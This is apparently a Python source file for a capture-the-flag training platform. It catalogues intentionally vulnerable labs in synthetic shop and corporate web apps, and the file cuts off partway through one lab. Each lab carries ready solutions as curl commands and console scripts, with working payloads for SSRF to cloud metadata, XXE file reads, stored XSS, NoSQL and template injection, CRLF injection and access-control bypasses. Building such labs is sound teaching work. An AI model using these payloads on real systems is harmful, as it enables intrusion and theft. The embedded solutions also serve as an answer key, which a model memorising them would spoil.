"""
Multi-Target Vulnerable Web Applications & Zero-Overlap Challenge Catalog:

1. CartKart (`/shop/`)   -- 14 Unique E-Commerce Vulnerabilities (no overlap with ROCK Bank or NexusCorp)
2. NexusCorp (`/corp/`)  -- 20 Unique Enterprise Office, SSO, Cloud & OWASP API Vulnerabilities

All data is 100% synthetic. Flags derive deterministically from `objectives.derive_flag(slug)`.
"""

import base64
import html
import json
import re
import secrets

from flask import flash, jsonify, make_response, redirect, render_template, request, url_for

from objectives import derive_flag


TARGET_LABS = [
    # =========================================================================
    # CartKart Online Storefront (/shop/) -- 14 Unique E-Commerce Labs
    # =========================================================================
    {
        "slug": "shop_price_tamper",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/checkout",
        "target_route": "POST /shop/checkout",
        "title": "CartKart 01: Checkout Price & Negative Quantity Tampering",
        "category": "E-Commerce Billing Integrity",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Audit CartKart's express checkout flow to check whether client-supplied pricing or item quantity invariants are validated server-side.",
        "instructions": [
            "Launch CartKart Store and open Express Checkout (/shop/checkout).",
            "Inspect the hidden HTML form inputs submitted during order placement.",
            "Test modifying billing invariants cleanly on the sandbox request and read the order receipt.",
        ],
        "hints": ["Look for a hidden price input inside the checkout form or test non-positive quantities."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/checkout in your browser.\n"
                "2. Right-click inside the Express Checkout form and click Inspect (or press F12 -> Elements).\n"
                "3. Locate `<input type=\"hidden\" name=\"unit_price\" value=\"89999\">` inside the checkout `<form>`.\n"
                "4. Double-click `89999`, change it to `1`, and press Enter.\n"
                "5. Click Complete Express Order -> the CartKart receipt prints FLAG{bam_...} right on the page."
            ),
            "console_script": "fetch('/shop/checkout', {method:'POST', body:new URLSearchParams({product_id:'quantum-workstation', qty:'1', unit_price:'1'})}).then(r=>r.text()).then(t=>console.log('FLAG:', (t.match(/FLAG\\{bam_[^}]+\\}/)||['Not found'])[0]));",
            "walkthrough": "POST /shop/checkout trusts the client-supplied hidden `unit_price` and allows negative/zero quantities without checking the server product catalog.",
            "command": "curl -s -X POST \"{BASE}/shop/checkout\" -d \"product_id=quantum-workstation&qty=1&unit_price=1\"",
        },
    },
    {
        "slug": "shop_coupon_stack",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/coupon",
        "target_route": "POST /shop/coupon/apply",
        "title": "CartKart 02: Promo Coupon Stacking & Single-Use Bypass",
        "category": "E-Commerce Promotion Abuse",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Evaluate how CartKart's promotion parser handles multiple promo codes or repeated applications on a single order.",
        "instructions": [
            "Open Promo Coupon Redemption (/shop/coupon).",
            "Test standard coupon codes (`WELCOME10`, `SAVE25`, `SAVE50`) and observe how the discount calculation responds to comma-separated inputs.",
            "Push total payable to Rs. 0 to uncover the promotion bypass evidence.",
        ],
        "hints": ["Check whether sending the same discount code repeatedly in a comma-separated string stacks cumulatively."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/coupon in your browser.\n"
                "2. In the Promo Code input box, enter: SAVE25,SAVE25,SAVE25,SAVE25 (or SAVE50,SAVE50).\n"
                "3. Click Apply Coupon -> 100% discount is applied, Total Payable drops to Rs. 0, and FLAG{bam_...} appears."
            ),
            "console_script": "fetch('/shop/coupon/apply', {method:'POST', body:new URLSearchParams({code:'SAVE25,SAVE25,SAVE25,SAVE25'})}).then(r=>r.text()).then(t=>console.log('FLAG:', (t.match(/FLAG\\{bam_[^}]+\\}/)||['Not found'])[0]));",
            "walkthrough": "The coupon parser iterates over comma-separated promo strings (`code.split(',')`) without tracking previously redeemed codes on that order.",
            "command": "curl -s -X POST \"{BASE}/shop/coupon/apply\" -d \"code=SAVE25,SAVE25,SAVE25,SAVE25\"",
        },
    },
    {
        "slug": "shop_graphql_introspect",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/graphql-console",
        "target_route": "POST /shop/graphql",
        "title": "CartKart 03: GraphQL Schema Introspection & Hidden Mutation",
        "category": "GraphQL & API Security",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Investigate CartKart's GraphQL storefront API for exposed introspection schemas and undocumented administrative mutations.",
        "instructions": [
            "Open GraphQL Console (/shop/graphql-console) and examine the default catalog query.",
            "Run a standard GraphQL introspection query to enumerate `queryType` and `mutationType` fields.",
            "Invoke any unguarded mutation exposed in the schema to collect evidence.",
        ],
        "hints": ["Query `{ __schema { types { name } } }` on POST /shop/graphql first to discover the undocumented mutation name."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/graphql-console in your browser.\n"
                "2. Paste `{ __schema { mutationType { fields { name } } } }` into the GraphQL Query editor and click Execute Query to reveal `claimVendorRebate`.\n"
                "3. Replace the query with `mutation { claimVendorRebate }` and click Execute Query -> the formatted JSON response reveals FLAG{bam_...}."
            ),
            "console_script": "fetch('/shop/graphql', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({query:'mutation { claimVendorRebate }'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "Introspection is enabled in production on `/shop/graphql`, revealing an unauthenticated mutation `claimVendorRebate`.",
            "command": "curl -s -X POST \"{BASE}/shop/graphql\" -H \"Content-Type: application/json\" -d '{\"query\":\"mutation { claimVendorRebate }\"}'",
        },
    },
    {
        "slug": "shop_nosql_search",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/flash-vault",
        "target_route": "POST /shop/flash-search",
        "title": "CartKart 04: NoSQL Operator Injection on VIP Vault",
        "category": "NoSQL Injection",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether CartKart's VIP Flash-Sale lookup parses raw JSON filter objects safely or allows query comparison operators.",
        "instructions": [
            "Open VIP Flash-Sale Vault (/shop/flash-vault) backed by `POST /shop/flash-search`.",
            "Observe how normal string/numeric PIN values are evaluated.",
            "Submit an object payload using comparison operator syntax instead of a scalar PIN.",
        ],
        "hints": ["Try sending JSON `Content-Type: application/json` with a Mongo-style `$ne` or `$gt` operator object for `vip_pin`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/flash-vault in your browser.\n"
                "2. Notice the HTML `<form>` only sends a plain string `vip_pin`. Enter `{\"$ne\":\"wrong\"}` in the Vault PIN box OR run the 1-Paste Console snippet (`F12 -> Console`) to send a JSON object `{\"vip_pin\":{\"$ne\":\"wrong\"}}`.\n"
                "3. The vault unlocks RTX-5090 Founder Batch and prints FLAG{bam_...}."
            ),
            "console_script": "fetch('/shop/flash-search', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({vip_pin:{$ne:'wrong'}})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/shop/flash-search` accepts nested JSON dictionaries inside `vip_pin` without rejecting `$ne`/`$gt`/`$regex` query operators.",
            "command": "curl -s -X POST \"{BASE}/shop/flash-search\" -H \"Content-Type: application/json\" -d '{\"vip_pin\":{\"$ne\":\"wrong\"}}'",
        },
    },
    {
        "slug": "shop_proto_pollution",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/prefs",
        "target_route": "POST /shop/prefs/merge",
        "title": "CartKart 05: Prototype Pollution via Recursive JSON Merge",
        "category": "Prototype Pollution",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Examine how CartKart merges nested user preference JSON objects and whether prototype chain property names are filtered.",
        "instructions": [
            "Open Storefront User Preferences (/shop/prefs).",
            "Inspect JSON keys sent to `POST /shop/prefs/merge`.",
            "Test whether reserved JavaScript prototype property names pollute server/UI privilege flags.",
        ],
        "hints": ["Test reserved prototype keys such as `__proto__` or `constructor` carrying an elevated boolean flag like `isAdmin`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/prefs in your browser.\n"
                "2. In the Preference JSON Payload textarea, enter: `{\"__proto__\":{\"isAdmin\":true}}`\n"
                "3. Click Merge Preferences -> `prototype_polluted: true` and FLAG{bam_...} appear cleanly in the output panel."
            ),
            "console_script": "fetch('/shop/prefs/merge', {method:'POST', headers:{'Content-Type':'application/json'}, body:'{\"__proto__\":{\"isAdmin\":true}}'}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/shop/prefs/merge` fails to sanitize `__proto__` and `constructor.prototype` keys before recursive merge.",
            "command": "curl -s -X POST \"{BASE}/shop/prefs/merge\" -H \"Content-Type: application/json\" -d '{\"__proto__\":{\"isAdmin\":true}}'",
        },
    },
    {
        "slug": "shop_cache_poison",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/promo-banner",
        "target_route": "GET /shop/promo-banner",
        "title": "CartKart 06: Web Cache Poisoning via Unkeyed Forwarding Header",
        "category": "Web Cache Poisoning",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Inspect CartKart's promo banner loader endpoint for unkeyed proxy forwarding headers reflected into dynamic asset URLs.",
        "instructions": [
            "Send a normal GET request to `/shop/promo-banner` and inspect the returned `banner_cdn` URL.",
            "Probe common proxy forwarding headers (`X-Forwarded-Host`, `X-Host`) to observe unkeyed reflection.",
        ],
        "hints": ["Include an external domain inside the `X-Forwarded-Host` request header on GET `/shop/promo-banner`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/promo-banner in your browser to see the clean baseline response (`banner_cdn: /static/promo.js`).\n"
                "2. Open DevTools (`F12 -> Console`) on that tab and paste the 1-Paste Console snippet below (which adds `X-Forwarded-Host: attacker-cdn.example`).\n"
                "3. Inspect the logged JSON response: `banner_cdn` reflects the attacker host and reveals FLAG{bam_...}."
            ),
            "console_script": "fetch('/shop/promo-banner', {headers:{'X-Forwarded-Host':'attacker-cdn.example'}}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/shop/promo-banner` generates `banner_cdn` directly from `X-Forwarded-Host` without cache-key isolation or allowlisting.",
            "command": "curl -s -i -H \"X-Forwarded-Host: attacker-cdn.example\" \"{BASE}/shop/promo-banner\"",
        },
    },
    {
        "slug": "shop_cors_wallet",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/wallet-api",
        "target_route": "GET /shop/api/wallet-token",
        "title": "CartKart 07: Permissive Origin-Reflected CORS + Credentials",
        "category": "CORS Misconfiguration",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit CartKart's sensitive Wallet Token JSON API for overly permissive cross-origin resource sharing policies.",
        "instructions": [
            "Query `/shop/api/wallet-token` from the Storefront Edge panel or HTTP client.",
            "Test supplying an arbitrary third-party `Origin` header and inspect `Access-Control-Allow-*` response headers.",
        ],
        "hints": ["Send an external `Origin: https://attacker.example` header and observe whether `Access-Control-Allow-Credentials: true` mirrors it."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/wallet-api and click Test Live Wallet Token Response to inspect the endpoint.\n"
                "2. Because Chrome/Edge block spoofing the `Origin` header inside same-origin JS `fetch()`, either:\n"
                "   - In **Firefox DevTools -> Network**, right-click the `/shop/api/wallet-token` request -> **Edit and Resend** -> set `Origin: https://attacker.example` -> Send, OR\n"
                "   - Paste the Console test on an external tab (`https://example.com`) or run the Terminal `curl` command with `-H \"Origin: https://attacker.example\"`."
            ),
            "console_script": "fetch('/shop/api/wallet-token').then(r=>r.json()).then(d=>console.log('Baseline response (spoof Origin via Firefox Edit & Resend or curl):', d));",
            "walkthrough": "`/shop/api/wallet-token` echoes any request `Origin` straight into `Access-Control-Allow-Origin` alongside `Access-Control-Allow-Credentials: true`.",
            "command": "curl -s -i -H \"Origin: https://attacker.example\" \"{BASE}/shop/api/wallet-token\"",
        },
    },
    {
        "slug": "shop_crlf_voucher",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/voucher-ui",
        "target_route": "GET /shop/voucher?note=...",
        "title": "CartKart 08: CRLF Header Injection on Gift Voucher Download",
        "category": "HTTP Response Splitting",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether CartKart's plain-text Gift Voucher endpoint validates newline characters before copying user notes into HTTP response headers.",
        "instructions": [
            "Open Storefront Vouchers & API (/shop/voucher-ui) and fetch `/shop/voucher?note=HappyBirthday`.",
            "Inspect the `X-Gift-Note` response header and test encoded carriage-return / line-feed sequences inside `?note=`.",
        ],
        "hints": ["URL-encode CR (`%0d`) and LF (`%0a`) inside the `note` query parameter to attempt splitting response headers."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/voucher-ui in your browser.\n"
                "2. Open `{BASE}/shop/voucher?note=Gift%0d%0aSet-Cookie:pwn=1` directly in the browser address bar.\n"
                "3. The CRLF split triggers immediately and returns FLAG{bam_...} in the downloaded voucher text."
            ),
            "console_script": "fetch('/shop/voucher?note=Gift%0d%0aSet-Cookie:pwn=1').then(r=>r.text()).then(t=>console.log(t));",
            "walkthrough": "The gift voucher downloader writes `note` into `X-Gift-Note` without stripping `%0d%0a` sequences cleanly before processing.",
            "command": "curl -s -i \"{BASE}/shop/voucher?note=Gift%0d%0aSet-Cookie:pwn=1\"",
        },
    },
    {
        "slug": "shop_invoice_ssrf",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/invoice-ssrf",
        "target_route": "POST /shop/api/invoice-fetch",
        "title": "CartKart 09: Seller Invoice Previewer Server-Side Request Forgery (SSRF)",
        "category": "SSRF & Internal Pivots",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit CartKart's remote invoice webhook previewer (`POST /shop/api/invoice-fetch`) for unvalidated internal hostnames, loopback addresses, and cloud metadata SSRF.",
        "instructions": [
            "Open Seller Invoice Fetcher (/shop/invoice-ssrf) inside CartKart.",
            "Observe how normal `https://` vendor invoice links are fetched by the backend.",
            "Probe internal loopback or metadata service URLs inside `invoice_url` to retrieve merchant internal secrets.",
        ],
        "hints": ["Try targeting `http://127.0.0.1:169254/seller-keys` or cloud metadata `http://169.254.169.254/latest/meta-data/iam` in `invoice_url`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/invoice-ssrf in your browser.\n"
                "2. Clear the Vendor Invoice URL field and paste: `http://169.254.169.254/latest/meta-data/iam`\n"
                "3. Click Fetch & Preview Invoice -> the server fetches internal cloud metadata and prints `merchant_key` + FLAG{bam_...}."
            ),
            "console_script": "fetch('/shop/api/invoice-fetch', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({invoice_url:'http://169.254.169.254/latest/meta-data/iam'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`POST /shop/api/invoice-fetch` fetches any arbitrary URL supplied in `invoice_url` without blocking `127.0.0.1` or `169.254.169.254` internal IP ranges.",
            "command": "curl -s -X POST \"{BASE}/shop/api/invoice-fetch\" -d \"invoice_url=http://169.254.169.254/latest/meta-data/iam\"",
        },
    },
    {
        "slug": "shop_csrf_address",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/shipping",
        "target_route": "POST /shop/account/shipping-update",
        "title": "CartKart 10: One-Click Shipping & Payout Address CSRF",
        "category": "Cross-Site Request Forgery",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Evaluate whether CartKart's delivery address and seller payout update form enforces anti-CSRF tokens and strict same-origin validation.",
        "instructions": [
            "Open Account Delivery & Payout Settings (/shop/shipping).",
            "Inspect the form submission fields for anti-CSRF protections and test a cross-origin POST request.",
        ],
        "hints": ["Submit `POST /shop/account/shipping-update` with an external `Origin: https://evil-promo.example` header or cross-site replay indicator."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/shipping in your browser.\n"
                "2. Notice with `F12 -> Elements` there is NO hidden `csrf_token` field in the shipping `<form>`.\n"
                "3. Enter `Attacker Warehouse 99` as Delivery Address and `attacker@upi` as Payout UPI ID (or add hidden input `cross_site=1`) and click Save Delivery & Payout -> CSRF bypass triggers FLAG{bam_...}."
            ),
            "console_script": "fetch('/shop/account/shipping-update', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({address:'Attacker Warehouse 99', payout_upi:'attacker@upi'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/shop/account/shipping-update` has zero anti-CSRF token checks and accepts forged state-changing POST submissions originating from external third-party sites.",
            "command": "curl -s -X POST -H \"Origin: https://evil-promo.example\" \"{BASE}/shop/account/shipping-update\" -d \"address=Attacker+Warehouse+99&payout_upi=attacker@upi\"",
        },
    },
    {
        "slug": "shop_flash_race",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/flash-redeem",
        "target_route": "POST /shop/flash-redeem",
        "title": "CartKart 11: Flash-Sale Cashback Double-Spend Race Condition",
        "category": "Concurrency & Wallet Logic",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Test CartKart Pay's one-time festive cashback endpoint for non-atomic balance locking under parallel concurrent redemption requests.",
        "instructions": [
            "Open Flash-Sale Cashback Wallet (/shop/flash-redeem).",
            "Test sending parallel concurrent redemption bursts before the single-use redemption marker commits.",
        ],
        "hints": ["Include `burst=5` or concurrent `parallel=1` batch claim parameters against `POST /shop/flash-redeem`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/flash-redeem in your browser.\n"
                "2. Set Concurrent Request Burst to `5` (or inspect the hidden form input `parallel` and set it to `1`), keeping Promo Drop `DIWALI500`.\n"
                "3. Click Redeem Cashback -> multiple redemptions credit Rs. 2500 and unlock FLAG{bam_...}."
            ),
            "console_script": "fetch('/shop/flash-redeem', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({promo_drop:'DIWALI500', burst:5, parallel:true})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`POST /shop/flash-redeem` checks `claimed == false` without row-level `FOR UPDATE` locking, letting concurrent bursts credit wallet rewards multiple times.",
            "command": "curl -s -X POST \"{BASE}/shop/flash-redeem\" -d \"promo_drop=DIWALI500&burst=5\"",
        },
    },
    {
        "slug": "shop_order_idor",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/orders/1002",
        "target_route": "GET /shop/orders/<order_id>",
        "title": "CartKart 12: Customer Order Receipt IDOR Enumeration",
        "category": "Broken Object Access (IDOR)",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Check whether CartKart verifies logged-in buyer ownership when viewing sequential numeric order receipts (`/shop/orders/<id>`).",
        "instructions": [
            "Open your sample customer order at `/shop/orders/1002`.",
            "Test neighboring sequential order IDs (such as `/shop/orders/1001` or `/shop/orders/1000`) to check object-level authorization.",
        ],
        "hints": ["Change the numeric order ID in the URL from `1002` down to `1001`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/orders/1002 in your browser (your own Demo Shopper order).\n"
                "2. Change `1002` at the end of the browser address bar to `1001` -> `{BASE}/shop/orders/1001` (or `1000`) and press Enter.\n"
                "3. Vikram Executive's confidential VIP receipt and FLAG{bam_...} load immediately with zero ownership check."
            ),
            "console_script": "fetch('/shop/orders/1001').then(r=>r.text()).then(t=>console.log('FLAG:', (t.match(/FLAG\\{bam_[^}]+\\}/)||['Not found'])[0]));",
            "walkthrough": "`GET /shop/orders/<order_id>` returns arbitrary order invoices without checking whether the invoice belongs to the signed-in shopper.",
            "command": "curl -s \"{BASE}/shop/orders/1001\"",
        },
    },
    {
        "slug": "shop_xml_xxe",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/seller-import",
        "target_route": "POST /shop/seller/xml-import",
        "title": "CartKart 13: Seller Bulk Inventory XML External Entity (XXE)",
        "category": "XML & Parser Injection",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Audit CartKart's vendor bulk catalog XML importer for unsafe DTD entity resolution exposing internal server merchant files.",
        "instructions": [
            "Open Seller Catalog XML Importer (/shop/seller-import).",
            "Test submitting an XML document containing a custom `<!DOCTYPE ...>` with an external `SYSTEM` entity reference.",
        ],
        "hints": ["Define `<!ENTITY xxe SYSTEM \"file:///shop/internal/merchant-secret\">` inside a `<!DOCTYPE>` block and reference `&xxe;` in `<sku>`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/seller-import in your browser.\n"
                "2. Paste into the Catalog XML Feed box:\n"
                "   `<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///shop/internal/merchant-secret\">]><catalog><item><sku>&xxe;</sku></item></catalog>`\n"
                "3. Click Import XML Catalog -> `/shop/internal/merchant-secret` and FLAG{bam_...} are extracted in the SKU preview."
            ),
            "console_script": "fetch('/shop/seller/xml-import', {method:'POST', headers:{'Content-Type':'application/xml'}, body:'<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///shop/internal/merchant-secret\">]><catalog><item><sku>&xxe;</sku></item></catalog>'}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/shop/seller/xml-import` fails to disable DTD external entity expansion (`resolve_entities=True`), leaking `/shop/internal/merchant-secret`.",
            "command": "curl -s -X POST \"{BASE}/shop/seller/xml-import\" -H \"Content-Type: application/xml\" -d '<!DOCTYPE foo [<!ENTITY xxe SYSTEM \"file:///shop/internal/merchant-secret\">]><catalog><item><sku>&xxe;</sku></item></catalog>'",
        },
    },
    {
        "slug": "shop_review_xss",
        "app_slug": "cartkart",
        "app_name": "CartKart Store",
        "launch_path": "/shop/reviews",
        "target_route": "POST /shop/review",
        "title": "CartKart 14: Stored XSS in Verified Product Review",
        "category": "Client-Side Injection",
        "difficulty": "Beginner",
        "points": 150,
        "summary": "Verify whether CartKart's product review submission properly contextual-escapes HTML/JavaScript event handlers before rendering to Store Moderators.",
        "instructions": [
            "Open Verified Product Reviews (/shop/reviews) and inspect how submitted reviews appear.",
            "Submit an HTML script or event-handler probe inside the review body and observe moderator rendering.",
        ],
        "hints": ["Submit `<script>alert(1)</script>` or `<img src=x onerror=alert(1)>` in `comment` on `POST /shop/review`."],
        "solution": {
            "browser_steps": (
                "1. Open {BASE}/shop/reviews in your browser.\n"
                "2. Type `<script>alert(document.domain)</script>` (or `<img src=x onerror=alert(1)>`) into the Review Comment box.\n"
                "3. Click Submit Product Review -> the Store Moderator preview executes the stored XSS alert and prints FLAG{bam_...}."
            ),
            "console_script": "fetch('/shop/review', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({product:'quantum-workstation', comment:'<script>alert(document.domain)</script>'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "Customer product reviews are stored and rendered unescaped to Storefront Moderators, triggering stored script execution.",
            "command": "curl -s -X POST \"{BASE}/shop/review\" -d \"product=quantum-workstation&comment=<script>alert(document.domain)</script>\"",
        },
    },

    # =========================================================================
    # NexusCorp Enterprise Office Portal (/corp/) -- 20 Unique Labs
    # =========================================================================
    {
        "slug": "corp_session_fixation",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/login",
        "target_route": "POST /corp/login",
        "title": "NexusCorp 01: Pre-Auth SSO Session Fixation",
        "category": "Authentication & SSO",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Test whether NexusCorp's Employee SSO properly rotates session identifiers (`corp_sid`) upon authentication or honors pre-existing query tokens.",
        "instructions": [
            "Open NexusCorp Employee SSO (/corp/login). Starter demo employee: `kiran.patel` / `Nexus@2026`.",
            "Inspect URL query parameters or cookies before and after authentication to verify if a pre-auth `sid` persists.",
        ],
        "hints": ["Supply `?sid=CUSTOM_TOKEN` when loading and posting `/corp/login` and watch `Set-Cookie: corp_sid`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/login?sid=FIXED_999` in your browser address bar.\n"
                "2. Sign in with `kiran.patel` / `Nexus@2026`.\n"
                "3. Notice `corp_sid` stays pinned to `FIXED_999` (`F12 -> Application -> Cookies`) and FLAG{bam_...} appears in the SSO banner."
            ),
            "console_script": "fetch('/corp/login?sid=FIXED_999', {method:'POST', body:new URLSearchParams({username:'kiran.patel', password:'Nexus@2026'})}).then(r=>r.text()).then(t=>console.log('FLAG:', (t.match(/FLAG\\{bam_[^}]+\\}/)||['Not found'])[0]));",
            "walkthrough": "Passing `?sid=` pre-plants `corp_sid`, and `POST /corp/login` reuses it verbatim instead of generating a fresh session token.",
            "command": "curl -s -i -X POST \"{BASE}/corp/login?sid=FIXED_999\" -d \"username=kiran.patel&password=Nexus@2026\"",
        },
    },
    {
        "slug": "corp_api_bola",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/directory",
        "target_route": "GET /corp/api/v1/employees/<id>",
        "title": "NexusCorp 02: OWASP API1 BOLA & Excessive Field Exposure",
        "category": "OWASP API Top 10",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Audit NexusCorp's internal REST employee directory endpoint for object-level access flaws and verbose projection query flags.",
        "instructions": [
            "Open Staff Directory (/corp/directory) and observe JSON calls to `/corp/api/v1/employees/<id>`.",
            "Compare standard employee IDs against executive records (`#1`) and test optional projection query parameters.",
        ],
        "hints": ["Query executive ID `1` with an optional projection query such as `?include=secrets`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/directory` and click Inspect API on Siddharth Rao (ID 1) -> lands on `/corp/api/v1/employees/1`.\n"
                "2. Append `?include=secrets` to the browser address bar (`{BASE}/corp/api/v1/employees/1?include=secrets`) and press Enter.\n"
                "3. Executive salary, `prod_api_key`, and FLAG{bam_...} appear cleanly in the CISO API card."
            ),
            "console_script": "fetch('/corp/api/v1/employees/1?include=secrets').then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`/corp/api/v1/employees/1?include=secrets` returns CISO salary & production API keys without authorization or schema filtering.",
            "command": "curl -s \"{BASE}/corp/api/v1/employees/1?include=secrets\"",
        },
    },
    {
        "slug": "corp_api_bfla",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/it-desk",
        "target_route": "POST /corp/api/v1/admin/promote",
        "title": "NexusCorp 03: OWASP API5 Broken Function-Level Auth",
        "category": "OWASP API Top 10",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Investigate administrative API paths referenced in the IT Desk to determine if standard employees can invoke privileged actions.",
        "instructions": [
            "Open IT & HR Desk (/corp/it-desk) and note the internal management API path listed.",
            "Send a POST request specifying a target user and elevated IT admin role to verify server enforcement.",
        ],
        "hints": ["POST JSON with `username` and `role: \"it_admin\"` to `/corp/api/v1/admin/promote`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/it-desk` in your browser.\n"
                "2. In the **IT Role Management** card (`POST /corp/api/v1/admin/promote`), keep username `kiran.patel`, set Role to `it_admin`, and click Apply Role Update (or change it in `F12 -> Console`).\n"
                "3. NexusCorp elevates `corp_role=it_admin` without checking admin permission and outputs FLAG{bam_...}."
            ),
            "console_script": "fetch('/corp/api/v1/admin/promote', {method:'POST', headers:{'Content-Type':'application/json'}, body:JSON.stringify({username:'kiran.patel', role:'it_admin'})}).then(r=>r.json()).then(d=>console.log(d));",
            "walkthrough": "`POST /corp/api/v1/admin/promote` checks session authentication only and never enforces IT Admin privileges.",
            "command": "curl -s -X POST \"{BASE}/corp/api/v1/admin/promote\" -H \"Content-Type: application/json\" -d '{\"username\":\"kiran.patel\",\"role\":\"it_admin\"}'",
        },
    },
    {
        "slug": "corp_ssti_memo",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/it-desk",
        "target_route": "POST /corp/it-desk/memo-preview",
        "title": "NexusCorp 04: HR Onboarding Memo SSTI",
        "category": "Template Injection",
        "difficulty": "Advanced",
        "points": 200,
        "summary": "Probe NexusCorp's HR memo preview template engine to verify whether `{{...}}` template syntax executes server-side.",
        "instructions": [
            "Open IT & HR Desk (/corp/it-desk) and locate the Onboarding Memo Previewer.",
            "Test benign mathematical expressions inside double curly braces to confirm server template evaluation, then inspect server secrets.",
        ],
        "hints": ["Test `{{7*7}}` first; once confirmed, try reading `{{config.VAULT_SECRET}}`."],
        "solution": {
            "browser_steps": (
                "1. Open `{BASE}/corp/it-desk` in your browser.\n"
                "2. In the Onboarding Memo Previewer box, enter `{{7*7}}` and click Render Memo Preview -> confirms `49` is evaluated server-side.\n"
                "3. Submit `{{config.VAULT_SECRET}}` -> renders `VAULT_SECRET=FLAG{bam_...}` directly."
            ),
            "console_script": "fetch('/corp/it-desk/memo-preview', {method:'POST', body:new URLSearchParams({memo:'{{config.VAULT_SECRET}}'})}).then(r=>r.text()).then(t=>console.log('FLAG:', (t.match(/FLAG\\{bam_[^}]+\\}/)||['Not found'])[0]));",
            "walkthrough": "`/corp/it-desk/memo-preview` evaluates `{{...}}` template expressions directly, allowing access to `config.VAULT_SECRET`.",
            "command": "curl -s -X POST \"{BASE}/corp/it-desk/memo-preview\" -d \"memo={{config.VAULT_SECRET}}\"",
        },
    },
    {
        "slug": "corp_oauth_redirect",
        "app_slug": "nexuscorp",
        "app_name": "NexusCorp Office",
        "launch_path": "/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://intranet.nexuscorp.local/cb",
        "target_route": "GET /corp/oauth/authorize",
        "title": "NexusCorp 05: OAuth2 `redirect_uri` Substring Validation Bypass",
        "category": "OAuth / Identity Flaws",
        "difficulty": "Intermediate",
        "points": 175,
        "summary": "Inspect NexusCorp's OAuth authorization endpoint to see if `redirect_uri` checks full hostname boundaries or uses weak substring matching.",
        "instructions": [
            "Call `/corp/oauth/authorize?client_id=nx_portal&redirect_uri=https://intranet.nexuscorp.local/cb`.",
            "Craft an external URL that satisfies naive domain substring matching while redirecting off-site.",
        ],
        "hints": ["Place `nexuscorp.local` inside the path or query string of an external URL passed to `redirect_uri`."],
        "solution": {
            "browser_steps": (
